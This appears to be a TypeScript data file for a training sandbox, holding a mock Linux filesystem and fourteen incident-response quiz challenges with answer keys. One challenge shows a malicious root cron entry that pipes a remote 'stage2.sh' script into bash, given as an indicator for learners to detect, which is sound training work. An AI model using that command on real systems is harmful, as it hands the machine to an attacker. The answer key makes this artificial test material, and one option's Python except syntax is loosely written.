import { SubjectId } from '../types';

export interface VirtualFile {
  path: string;
  mode: string;
  owner: string;
  content: string;
}

export interface IncidentChallenge {
  id: string;
  title: string;
  subject: SubjectId;
  difficulty: 'Beginner' | 'Intermediate' | 'Advanced';
  artifactTitle: string;
  artifactBody: string;
  question: string;
  options: string[];
  correctIndex: number;
  explanation: string;
}

export const INITIAL_DIRS: string[] = [
  '/',
  '/home',
  '/home/student',
  '/home/student/scripts',
  '/etc',
  '/etc/app',
  '/etc/nginx',
  '/var',
  '/var/www',
  '/var/log',
  '/var/log/nginx',
  '/tmp',
];

export const INITIAL_VFS: Record<string, VirtualFile> = {
  '/home/student/readme.txt': {
    path: '/home/student/readme.txt',
    mode: '-rw-r--r--',
    owner: 'student:student',
    content: [
      'Nexvory Linux Sandbox v2.0',
      'Try: ls -la /etc/app, cat /var/log/auth.log | grep Failed, ss -tulnp',
      'Missions: chmod 600 /etc/app/secrets.conf, systemctl start nginx, sudo ufw deny from 203.0.113.45 to any port 22',
    ].join('\n'),
  },
  '/home/student/scripts/healthcheck.py': {
    path: '/home/student/scripts/healthcheck.py',
    mode: '-rwxr-xr-x',
    owner: 'student:student',
    content: [
      '#!/usr/bin/env python3',
      'import json',
      'STATUS_URL = "http://127.0.0.1:8080/health"',
      'print(json.dumps({"service": "api", "target": STATUS_URL}))',
    ].join('\n'),
  },
  '/etc/hosts': {
    path: '/etc/hosts',
    mode: '-rw-r--r--',
    owner: 'root:root',
    content: [
      '127.0.0.1 localhost nexvory-lab',
      '10.20.4.80 db.internal',
      '192.168.10.25 api.nexvory.local',
    ].join('\n'),
  },
  '/etc/resolv.conf': {
    path: '/etc/resolv.conf',
    mode: '-rw-r--r--',
    owner: 'root:root',
    content: [
      'nameserver 1.1.1.1',
      'nameserver 8.8.8.8',
      'search nexvory.local',
    ].join('\n'),
  },
  '/etc/app/secrets.conf': {
    path: '/etc/app/secrets.conf',
    mode: '-rwxrwxrwx',
    owner: 'root:app',
    content: 'DB_HOST=10.20.4.80\nDB_USER=nexvory_svc\nAPI_TOKEN=redacted_demo_secret',
  },
  '/etc/nginx/nginx.conf': {
    path: '/etc/nginx/nginx.conf',
    mode: '-rw-r--r--',
    owner: 'root:root',
    content: [
      'server {',
      '    listen 80 default_server;',
      '    server_name api.nexvory.local;',
      '    location / {',
      '        proxy_pass http://127.0.0.1:8080;',
      '    }',
      '}',
    ].join('\n'),
  },
  '/var/www/deploy.sh': {
    path: '/var/www/deploy.sh',
    mode: '-rw-r--r--',
    owner: 'root:deploy',
    content: '#!/usr/bin/env bash\nset -e\nsystemctl reload nginx\necho "Deploy complete"',
  },
  '/var/log/auth.log': {
    path: '/var/log/auth.log',
    mode: '-rw-r-----',
    owner: 'root:adm',
    content: [
      'Dec 02 18:10:04 srv1 sshd[2104]: Accepted publickey for kishan from 192.168.10.25 port 54012 ssh2',
      'Dec 02 18:14:11 srv1 sshd[2188]: Failed password for invalid user admin from 203.0.113.45 port 44102 ssh2',
      'Dec 02 18:14:13 srv1 sshd[2188]: Failed password for invalid user root from 203.0.113.45 port 44105 ssh2',
      'Dec 02 18:14:16 srv1 sshd[2188]: Failed password for invalid user deploy from 203.0.113.45 port 44110 ssh2',
      'Dec 02 18:14:19 srv1 sshd[2188]: Failed password for invalid user postgres from 203.0.113.45 port 44119 ssh2',
      'Dec 02 18:19:02 srv1 sudo[2241]: student : TTY=pts/0 ; PWD=/home/student ; USER=root ; COMMAND=/usr/bin/systemctl status nginx',
    ].join('\n'),
  },
  '/var/log/nginx/error.log': {
    path: '/var/log/nginx/error.log',
    mode: '-rw-r--r--',
    owner: 'www-data:adm',
    content: [
      '2026/12/02 19:01:12 [error] 1042#0: *41 connect() failed (111: Connection refused) while connecting to upstream, client: 192.168.10.25, server: api.local, upstream: "http://127.0.0.1:8080/health"',
      '2026/12/02 19:02:05 [warn] 1042#0: worker_connections approaching 90% capacity',
    ].join('\n'),
  },
  '/var/log/syslog': {
    path: '/var/log/syslog',
    mode: '-rw-r-----',
    owner: 'syslog:adm',
    content: [
      'Dec 02 18:05:00 nexvory-lab systemd[1]: Started PostgreSQL Cluster 16-main.',
      'Dec 02 18:05:02 nexvory-lab systemd[1]: Started OpenBSD Secure Shell server.',
      'Dec 02 18:45:12 nexvory-lab kernel: [ 1420.112] eth0: Link is Up - 1Gbps/Full - flow control rx/tx',
      'Dec 02 19:00:01 nexvory-lab CRON[2401]: (root) CMD (/usr/local/bin/backup-metrics.sh)',
    ].join('\n'),
  },
};

export const PYTHON_PRESETS: Array<{ label: string; code: string }> = [
  {
    label: 'Safe Config Lookup',
    code: `# Safe dictionary lookup with .get() fallback\nconfig = {"host": "10.20.4.80", "tls": True}\nport = config.get("port", 8443)\nprint(f"Connecting to {config['host']}:{port} (TLS={config['tls']})")`,
  },
  {
    label: 'Log Severity Counter',
    code: `logs = ["INFO boot", "ERROR timeout", "WARN high_cpu", "ERROR refused", "INFO ok"]\nerrors = 0\nfor line in logs:\n    if "ERROR" in line:\n        errors += 1\nprint(f"Total errors found: {errors}")`,
  },
  {
    label: 'Try / Except Guard',
    code: `raw_ports = ["22", "443", "bad_port"]\nfor p in raw_ports:\n    try:\n        num = int(p)\n        print(f"Validated TCP port: {num}")\n    except ValueError as err:\n        print(f"Skipped invalid input -> {err}")`,
  },
];

export const INCIDENT_CHALLENGES: IncidentChallenge[] = [
  {
    id: 'ch-ssh-bruteforce',
    title: '01. SSH Brute-Force Source Detection',
    subject: 'cybersecurity',
    difficulty: 'Beginner',
    artifactTitle: '/var/log/auth.log',
    artifactBody:
      'Dec 02 18:10:04 srv1 sshd[2104]: Accepted publickey for kishan from 192.168.10.25 port 54012 ssh2\n' +
      'Dec 02 18:14:11 srv1 sshd[2188]: Failed password for invalid user admin from 203.0.113.45 port 44102 ssh2\n' +
      'Dec 02 18:14:13 srv1 sshd[2188]: Failed password for invalid user root from 203.0.113.45 port 44105 ssh2\n' +
      'Dec 02 18:14:16 srv1 sshd[2188]: Failed password for invalid user deploy from 203.0.113.45 port 44110 ssh2',
    question: 'Which source IP is performing automated SSH credential guessing, and how should UFW block it?',
    options: [
      '203.0.113.45 · sudo ufw deny from 203.0.113.45 to any port 22',
      '192.168.10.25 · sudo ufw deny from 192.168.10.25 to any port 22',
      '203.0.113.45 · chmod 777 /var/log/auth.log',
      '127.0.0.1 · systemctl stop sshd',
    ],
    correctIndex: 0,
    explanation:
      '192.168.10.25 authenticated cleanly via publickey, whereas 203.0.113.45 is probing invalid users (admin, root, deploy) and should be blocked on TCP/22.',
  },
  {
    id: 'ch-nginx-upstream',
    title: '02. Nginx 502 Bad Gateway Triage',
    subject: 'linux',
    difficulty: 'Beginner',
    artifactTitle: '/var/log/nginx/error.log',
    artifactBody:
      '2026/12/02 19:01:12 [error] 1042#0: *41 connect() failed (111: Connection refused) while connecting to upstream, upstream: "http://127.0.0.1:8080/health"',
    question: 'What is the root cause of the 502 error reported by Nginx?',
    options: [
      'The backend application listening on 127.0.0.1:8080 is down or stopped',
      'DNS resolution for google.com timed out',
      'The browser blocked TLS 1.3 cookies',
      'Disk space on /tmp exceeded 100%',
    ],
    correctIndex: 0,
    explanation:
      'Error 111 (Connection refused) on 127.0.0.1:8080 means Nginx is running, but the upstream backend service on port 8080 is not listening.',
  },
  {
    id: 'ch-secrets-perms',
    title: '03. Exposed Application Secrets Audit',
    subject: 'linux',
    difficulty: 'Beginner',
    artifactTitle: 'ls -l /etc/app/secrets.conf',
    artifactBody: '-rwxrwxrwx 1 root app 142 Dec 02 18:00 /etc/app/secrets.conf',
    question: 'Which command locks down this file so only the owner (root) can read and write it?',
    options: [
      'chmod 0600 /etc/app/secrets.conf',
      'chmod 0755 /etc/app/secrets.conf',
      'chmod +x /etc/app/secrets.conf',
      'chmod 0444 /etc/app/secrets.conf && chmod +w /etc/app/secrets.conf',
    ],
    correctIndex: 0,
    explanation:
      'Mode 0600 grants read/write (6) strictly to the owner and removes all group and world permissions (00).',
  },
  {
    id: 'ch-socket-conflict',
    title: '04. Listening Port & Socket Inspection',
    subject: 'networking',
    difficulty: 'Intermediate',
    artifactTitle: 'ss -tulnp',
    artifactBody:
      'Netid  State   Recv-Q  Send-Q  Local Address:Port   Peer Address:Port  Process\n' +
      'tcp    LISTEN  0       128     0.0.0.0:80           0.0.0.0:*          users:(("apache2",pid=912,fd=4))\n' +
      'tcp    LISTEN  0       511     127.0.0.1:5432       0.0.0.0:*          users:(("postgres",pid=1140,fd=6))',
    question: 'Why does `systemctl start nginx` fail with "Address already in use" on port 80?',
    options: [
      'apache2 (PID 912) is already bound to 0.0.0.0:80',
      'postgres (PID 1140) is blocking port 80',
      'Port 80 is only available for UDP traffic',
      'Loopback 127.0.0.1 cannot listen on port 5432',
    ],
    correctIndex: 0,
    explanation:
      '`ss -tulnp` shows apache2 already listening on 0.0.0.0:80, preventing Nginx from binding the same TCP port.',
  },
  {
    id: 'ch-python-keyerror',
    title: '05. Python Automation Worker Traceback',
    subject: 'python',
    difficulty: 'Beginner',
    artifactTitle: 'worker.py Traceback',
    artifactBody:
      'Traceback (most recent call last):\n' +
      '  File "worker.py", line 14, in process_event\n' +
      '    region = payload["region"]\n' +
      "KeyError: 'region'",
    question: 'Which refactor prevents this worker crash when optional "region" keys are omitted?',
    options: [
      'region = payload.get("region", "us-east-1")',
      'region = payload.pop("region")',
      'region = int(payload["region"])',
      'region = payload.keys("us-east-1")',
    ],
    correctIndex: 0,
    explanation:
      '`dict.get(key, default)` safely returns the fallback value instead of throwing `KeyError` when a key is missing.',
  },
  {
    id: 'ch-routing-drop',
    title: '06. Missing Default Gateway Diagnosis',
    subject: 'networking',
    difficulty: 'Intermediate',
    artifactTitle: 'ip route show',
    artifactBody:
      '192.168.10.0/24 dev eth0 proto kernel scope link src 192.168.10.25 metric 100',
    question: 'This host can ping 192.168.10.1 (LAN router) but fails to reach 8.8.8.8. What is missing?',
    options: [
      'A default route (`default via 192.168.10.1 dev eth0`) in the routing table',
      'An IPv4 loopback address on eth0',
      'A MAC address on DNS server 8.8.8.8',
      'Turning off ARP broadcasts',
    ],
    correctIndex: 0,
    explanation:
      'Without a `default via <gateway>` route, the kernel has no route for off-subnet internet destinations like 8.8.8.8.',
  },
  {
    id: 'ch-inode-exhaustion',
    title: '07. "No space left on device" With Free GBs',
    subject: 'linux',
    difficulty: 'Intermediate',
    artifactTitle: 'df -h && df -i',
    artifactBody:
      '$ df -h /var\nFilesystem      Size  Used Avail Use% Mounted on\n/dev/nvme0n1p2   50G   19G   31G  38% /var\n\n' +
      '$ df -i /var\nFilesystem      Inodes   IUsed   IFree IUse% Mounted on\n/dev/nvme0n1p2 3276800 3276800       0  100% /var',
    question: 'Services fail to write new files in `/var` even though 31G of disk space is free. Why?',
    options: [
      'All filesystem inodes (IUse% 100%) are exhausted by millions of tiny files',
      'Swap memory is disabled in /etc/fstab',
      'The filesystem is encrypted with read-only LUKS keys',
      'Nginx closed TCP keepalive connections',
    ],
    correctIndex: 0,
    explanation:
      '`df -i` reveals `IFree = 0` (100% inode usage). Even with 31G of blocks free, no new files can be created until tiny orphan files (e.g., spool/session files) are purged.',
  },
  {
    id: 'ch-oom-killer',
    title: '08. Sudden Worker Exit Code 137 (OOM Killer)',
    subject: 'linux',
    difficulty: 'Intermediate',
    artifactTitle: 'dmesg -T | tail -n 4',
    artifactBody:
      '[Tue Dec 02 19:12:44 2026] python3 invoked oom-killer: gfp_mask=0x140cca(GFP_HIGHUSER_MOVABLE), order=0\n' +
      '[Tue Dec 02 19:12:44 2026] Out of memory: Killed process 4812 (python3) total-vm:3984120kB, anon-rss:3640112kB\n' +
      '[Tue Dec 02 19:12:44 2026] oom_reaper: reaped process 4812 (python3), now anon-rss:0kB',
    question: 'Why did the batch job `python3` (PID 4812) vanish abruptly with exit status 137?',
    options: [
      'The Linux kernel OOM killer sent SIGKILL because python3 exhausted available RAM',
      'A user pressed Ctrl+C (SIGINT) in tmux',
      'The file descriptor limit ulimit -n was set to 1024',
      'systemd restarted the host due to an invalid SSH key',
    ],
    correctIndex: 0,
    explanation:
      'Exit code 137 = 128 + 9 (SIGKILL). `dmesg` confirms the kernel Out-Of-Memory killer terminated PID 4812 after anon-rss hit ~3.6 GB.',
  },
  {
    id: 'ch-dns-timeout',
    title: '09. DNS Resolution Failure on App Server',
    subject: 'networking',
    difficulty: 'Beginner',
    artifactTitle: 'cat /etc/resolv.conf && dig api.nexvory.com',
    artifactBody:
      '$ cat /etc/resolv.conf\nnameserver 10.99.99.254\n\n' +
      '$ dig api.nexvory.com\n;; connection timed out; no servers could be reached',
    question: 'External IPs respond to `ping 1.1.1.1`, yet `curl https://api.nexvory.com` fails. What is the fastest fix?',
    options: [
      'Update `/etc/resolv.conf` (or Netplan DNS) to a reachable nameserver like `1.1.1.1` or `8.8.8.8`',
      'Flush the ARP cache on eth0',
      'Change `/etc/nginx/nginx.conf` worker_processes to 4',
      'Disable TCP port 443 on the firewall',
    ],
    correctIndex: 0,
    explanation:
      'IP connectivity works (`ping 1.1.1.1`), proving the network is up, while `dig` times out reaching the configured nameserver `10.99.99.254`.',
  },
  {
    id: 'ch-cron-backdoor',
    title: '10. Suspicious Cron Persistence Indicator',
    subject: 'cybersecurity',
    difficulty: 'Intermediate',
    artifactTitle: '/etc/cron.d/telemetry-sync',
    artifactBody:
      '# m h dom mon dow user  command\n' +
      '*/5 * * * * root curl -fsSL http://198.51.100.77/stage2.sh | bash >/dev/null 2>&1',
    question: 'You discover this file during an IR sweep. Why is it classified as high-severity persistence?',
    options: [
      'It downloads and pipes an untrusted remote script directly into a root bash shell every 5 minutes',
      'It rotates /var/log/syslog every Sunday at midnight',
      'Cron jobs running every 5 minutes always cause kernel panics',
      'It only runs for the unprivileged nobody user',
    ],
    correctIndex: 0,
    explanation:
      'Executing remote code via `curl ... | bash` as `root` every 5 minutes is a textbook attacker persistence mechanism (MITRE ATT&CK T1053.003).',
  },
  {
    id: 'ch-tls-expired',
    title: '11. HTTPS Handshake Failure Investigation',
    subject: 'cybersecurity',
    difficulty: 'Intermediate',
    artifactTitle: 'openssl s_client -connect api.nexvory.local:443',
    artifactBody:
      'subject=CN = api.nexvory.local\n' +
      'issuer=C = US, O = Let\'s Encrypt, CN = R10\n' +
      'notBefore=Sep 01 00:00:00 2026 GMT\n' +
      'notAfter=Nov 30 23:59:59 2026 GMT\n' +
      'Verify return code: 10 (certificate has expired)',
    question: 'Today is Dec 02, 2026. Why are API clients rejecting TLS connections to `api.nexvory.local`?',
    options: [
      'The TLS certificate expired on Nov 30, 2026 and needs renewal/reload',
      'The server is using HTTP/2 instead of HTTP/1.1',
      'Port 443 is blocked by UFW',
      'DNS AAAA record is missing',
    ],
    correctIndex: 0,
    explanation:
      '`notAfter=Nov 30 23:59:59 2026 GMT` and Verify code 10 show the X.509 certificate expired 2 days ago; run `certbot renew` and reload Nginx.',
  },
  {
    id: 'ch-python-jsondecode',
    title: '12. Webhook Consumer JSONDecodeError',
    subject: 'python',
    difficulty: 'Intermediate',
    artifactTitle: 'webhook_consumer.py Log',
    artifactBody:
      'resp = requests.get(endpoint, timeout=5)  # HTTP 503 Service Unavailable, body="<html>503 Busy</html>"\n' +
      'data = resp.json()\n' +
      'json.decoder.JSONDecodeError: Expecting value: line 1 column 1 (char 0)',
    question: 'How should the Python script guard against non-JSON error responses from upstream APIs?',
    options: [
      'Call `resp.raise_for_status()` and wrap `resp.json()` in `try/except requests.RequestException, ValueError`',
      'Replace `requests.get` with `os.system("ping")`',
      'Pass `json.dumps(resp)` before reading headers',
      'Ignore HTTP 503 codes and index `resp.text[0]`',
    ],
    correctIndex: 0,
    explanation:
      'Checking `resp.raise_for_status()` catches 4xx/5xx HTML pages before calling `.json()`, and catching `ValueError` prevents malformed bodies from crashing the worker.',
  },
  {
    id: 'ch-k8s-probe',
    title: '13. Cloud Container CrashLoopBackOff',
    subject: 'cloud',
    difficulty: 'Intermediate',
    artifactTitle: 'kubectl describe pod api-7b9d4c',
    artifactBody:
      'State:          Waiting (CrashLoopBackOff)\n' +
      'Last State:     Terminated (Reason: Error, Exit Code: 137)\n' +
      'Events:\n' +
      '  Warning  Unhealthy  Liveness probe failed: Get "http://10.42.0.18:9000/healthz": dial tcp 10.42.0.18:9000: connect: connection refused\n' +
      '  Normal   Killing    Container api failed liveness probe, will be restarted',
    question: 'The container logs show `Listening on 0.0.0.0:8080`, yet Kubernetes keeps killing it. What is wrong?',
    options: [
      'The livenessProbe is targeting port 9000 instead of the app port 8080',
      'The container image lacks Python 3.12',
      'The node has too many persistent volumes attached',
      'BGP ASN 65001 is misconfigured on the ingress',
    ],
    correctIndex: 0,
    explanation:
      'The app listens on 8080 while the Pod spec probes port 9000. Updating `livenessProbe.httpGet.port` to `8080` fixes the restart loop.',
  },
  {
    id: 'ch-vlan-trunk',
    title: '14. Switch Trunk Missing VLAN 30',
    subject: 'networking',
    difficulty: 'Advanced',
    artifactTitle: 'show interfaces trunk',
    artifactBody:
      'Port        Mode         Encapsulation  Status        Native vlan\n' +
      'Gi0/1       on           802.1q         trunking      1\n\n' +
      'Port        Vlans allowed on trunk\n' +
      'Gi0/1       1,10,20',
    question: 'Hosts on VLAN 30 can communicate locally on Switch-A, but cannot reach the router across trunk `Gi0/1`. Why?',
    options: [
      'VLAN 30 is missing from `switchport trunk allowed vlan` on Gi0/1',
      'Native VLAN 1 must be changed to VLAN 999 for IPv4 ARP to work',
      '802.1q encapsulation drops all untagged frames',
      'Spanning-tree blocked VLAN 10 on Gi0/1',
    ],
    correctIndex: 0,
    explanation:
      'Only VLANs 1, 10, and 20 are allowed on trunk Gi0/1. Adding VLAN 30 (`switchport trunk allowed vlan add 30`) restores inter-switch forwarding.',
  },
];
